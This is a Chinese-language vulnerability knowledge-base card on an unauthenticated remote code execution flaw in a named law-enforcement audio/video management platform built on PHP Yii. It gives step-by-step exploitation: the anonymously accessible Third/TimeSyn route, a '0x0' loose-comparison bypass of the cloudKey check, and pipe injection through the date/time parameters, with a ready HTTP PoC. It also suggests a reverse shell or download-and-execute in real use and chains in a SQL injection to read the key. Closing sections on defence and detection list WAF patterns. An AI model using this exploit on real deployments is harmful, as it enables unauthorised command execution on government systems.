---
id: web-php-rce-yii-av-platform-third-timesyn-cloudkey-0x0-command-injection
title: 执法视音频综合管理平台未授权 RCE：Yii accessRules 允许 third 控制器匿名访问，cloudKey 弱比较 0x0 绕过校验后 exec 拼接 date/time 参数命令注入
type: scenario
domain: web
path: web/php/rce
technique: yii-accessrules-third-timesyn-cloudkey-0x0-exec-command-injection
tags:
- php
- yii
- accessrules
- auth-bypass
- weak-comparison
- command-injection
- exec
- rce
- windows
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1172
  verified_at: '2026-12-13T16:44:30+08:00'
  notes: 已对照原文全文与2张图核对：UController::accessRules 中 third 控制器 users=[*] 匿名放行、actionTimeSyn 入口条件与 $_POST[cloudKey]!=$cloudKey 宽松比较、cloudKey=0x0 在 PHP8 前数字转换绕过、exec 拼接 date/time 的 Windows 管道注入，均与原文及任务管理器计算器截图一致；PoC 与原文一致；PHP8 起失效的版本边界已在卡内注明；已记录 cloudKey 可由 RelMedia/FindById 注入读取。未复现。
url: /docs/web/php/rce/web-php-rce-yii-av-platform-third-timesyn-cloudkey-0x0-command-injection/
draft: false
kb_aliases:
- 执法视音频综合管理平台 RCE
- Yii accessRules 未授权控制器
- Third/TimeSyn 命令注入
- cloudKey 0x0 弱比较绕过
- exec date time 参数注入
- Windows 管道命令注入
---

## 一句话结论

该平台基于 Yii 自定义鉴权基类 `UController::accessRules()` 做访问控制，规则中 `third` 控制器被允许 `users => ["*"]` 匿名访问；其 `ThirdController::actionTimeSyn()` 先用 `$_POST["cloudKey"] != $cloudKey` 做宽松比较校验（默认安装 `cloudKey` 为 0/空，传入字符串 `0x0` 在 PHP 8 之前被转成数字 0 而通过），随后把 `date`/`time` 参数直接拼进 `@exec("date {$_POST["date"]}")`、`@exec("time {$_POST["time"]}")`，Windows 下用管道即可未授权执行任意命令。

## 原理

- **鉴权粒度是控制器级**：Yii 的 `CController::accessRules()` 按顺序匹配、末尾 `deny *`。该平台的 `UController::accessRules()` 对 `third` 控制器整类放行匿名用户（`"controllers" => array("third"), "users" => array("*")`），于是 `Third` 控制器下所有 action 均无需登录。
- **绕过入口 guard**：`actionTimeSyn()` 开头
  `if (!isset($_POST["cloudKey"]) && isset($_POST["date"]) && isset($_POST["time"]) || empty($_POST["cloudKey"])) { return NULL; }`。
  `&&` 优先级高于 `||`，请求同时带 `date`/`time` 时第一段为假；`cloudKey=0x0` 是非空字符串，`empty()` 为假，因此不返回。
- **弱比较通过密钥校验**：随后 `$cloudKey = SysConfig::model()->findConfigByItem("cloudKey"); if ($_POST["cloudKey"] != $cloudKey) { return NULL; }`。默认安装 `cloudKey` 为 0/空值；在 PHP 8 之前，数字与字符串的宽松比较会把字符串按数字转换，`"0x0"` 的前导数字为 0，于是 `"0x0" == 0` 成立，校验被绕过。PHP 8 起数字与非数字字符串比较改为按字符串比较，该技巧失效。
- **命令注入**：校验通过后执行 `@exec("date {$_POST["date"]}")` 与 `@exec("time {$_POST["time"]}")`，参数未做 `escapeshellarg` 等处理；Windows 的 `cmd.exe` 会解释 `|`、`&`、`&&` 等元字符。`date=|cmd.exe /c calc` 实际执行 `date |cmd.exe /c calc`，即把 `date` 的输出通过管道交给 `cmd.exe /c calc`，从而运行任意命令。
- **为什么成立**：控制器级白名单把该控制器整体暴露给匿名用户；口令/密钥校验使用 `!=` 宽松比较而非严格比较并缺乏类型约束；`exec` 拼接未转义的用户输入。三者叠加即未授权 RCE，且默认安装无需任何凭据。

## 触发条件

- 目标为该系统默认安装：`cloudKey` 未配置（0/空），或攻击者已知 cloudKey（可通过同产品的前台 SQL 注入从 `sys_config` 表读取）。
- PHP 版本低于 8（数字与非数字字符串宽松比较的转换行为），使 `cloudKey=0x0` 能通过 `!=` 校验。
- 应用运行在 Windows（`date`/`time` 为 cmd 内建命令，注入使用 `|` 等 cmd 元字符）；若在 Linux 上则需按 shell 语义调整载荷。
- `Third` 控制器可经 `index.php?r=Third/TimeSyn` 路由匿名访问（`accessRules` 放行），且 `exec` 未被禁用。

## 利用步骤

1. 确认目标为该系统（Windows 部署常见），直接请求 `http://target/index.php?r=Third/TimeSyn`，无需会话。
2. 发送 POST：`cloudKey=0x0&date=|cmd.exe+/c+calc&time=1`，同时带上 `date`、`time` 两个参数以满足入口条件。
3. `cloudKey=0x0` 通过 `empty()` 与 `!=` 校验后，`exec("date |cmd.exe /c calc")` 触发命令执行，`exec("time 1")` 正常返回，响应 `1`。
4. 若目标已配置 cloudKey，先利用 `RelMedia/FindById` 前台 SQL 注入查询 `sys_config` 中的 `cloudKey` 值，再按实际值构造 `cloudKey=<真实值>`。
5. 验证：在目标主机任务管理器中看到计算器（原文实测 Windows Server 2012 R2），实战可换成写文件、下载执行或反弹 shell。

## PoC

```http
POST /index.php?r=Third/TimeSyn HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Content-Length: 41

cloudKey=0x0&date=|cmd.exe+/c+calc&time=1
```

服务端实际拼出的命令：

```text
date |cmd.exe /c calc
time 1
```

原文在 Windows Server 2012 R2 部署环境验证，任务管理器出现 `Windows 计算器` 进程。

## 变体与关联

- **元字符变体**：除 `|` 外，`&`、`&&`、`||` 等 cmd 元字符均可；`date` 与 `time` 两个参数都可注入，任一即可。
- **cloudKey 获取变体**：若默认 cloudKey 被修改，先用 [[web-generic-sqli-yii-relmedia-findbyid-controller-inheritance-unauth-error-injection]] 从前台报错注入读出 `sys_config` 的 cloudKey。
- **同根因的其它入口**：同样是 `UController::accessRules` 白名单遗漏——凡列入 `users => ["*"]` 的控制器/action，或像 `RelMediaController` 那样直接继承 Yii `CController` 而绕过自定义鉴权基类的控制器，都应逐个审计其 action。另一同族案例：[[web-php-rce-esm-console-page-controller-cmd-exec]]（业务控制器继承无会话校验的 ApiController，action 直接把参数交给 exec）。
- **弱比较通用手法**：`!=`/`==` 宽松比较配合数字与非数字字符串（`0x0`、`0e...` 等）的 PHP 版本差异，是绕过“空口令/默认密钥”校验的常见手法；参见 [[web-generic-auth-php-md5-loose-comparison-error-code]]、[[web-php-deserialization-weak-compare-bool-true]]。

## 检测与防御

- **鉴权**：`accessRules` 改为 action 级最小白名单，禁止对控制器整类 `users => ["*"]`；所有控制器统一经过同一鉴权基类/过滤器，禁止业务控制器直接继承 `CController` 绕过。
- **校验**：密钥/口令比较使用 `!==`/`===` 并显式类型转换；不要把默认空值当作合法密钥；cloudKey 为空时应直接拒绝请求而不是放行。
- **命令执行**：取消 `exec("date $input")` 这类拼接，改用参数化 API（如 `proc_open` 数组形式）或白名单日期格式校验（`^\d{4}-\d{2}-\d{2}$`、`^\d{2}:\d{2}(:\d{2})?$`）。
- **检测**：WAF/日志关注 `r=Third/TimeSyn` 请求中 `cloudKey=0x`、`date`/`time` 参数内含 `|`、`&`、`cmd.exe`、`powershell` 等特征；主机侧监控 Web 进程（php-cgi/apache）派生的 `cmd.exe` 子进程。
- **版本**：升级到 PHP 8 可让 `0x0` 弱比较失效，但只是纵深防御，鉴权与命令拼接仍需修复。
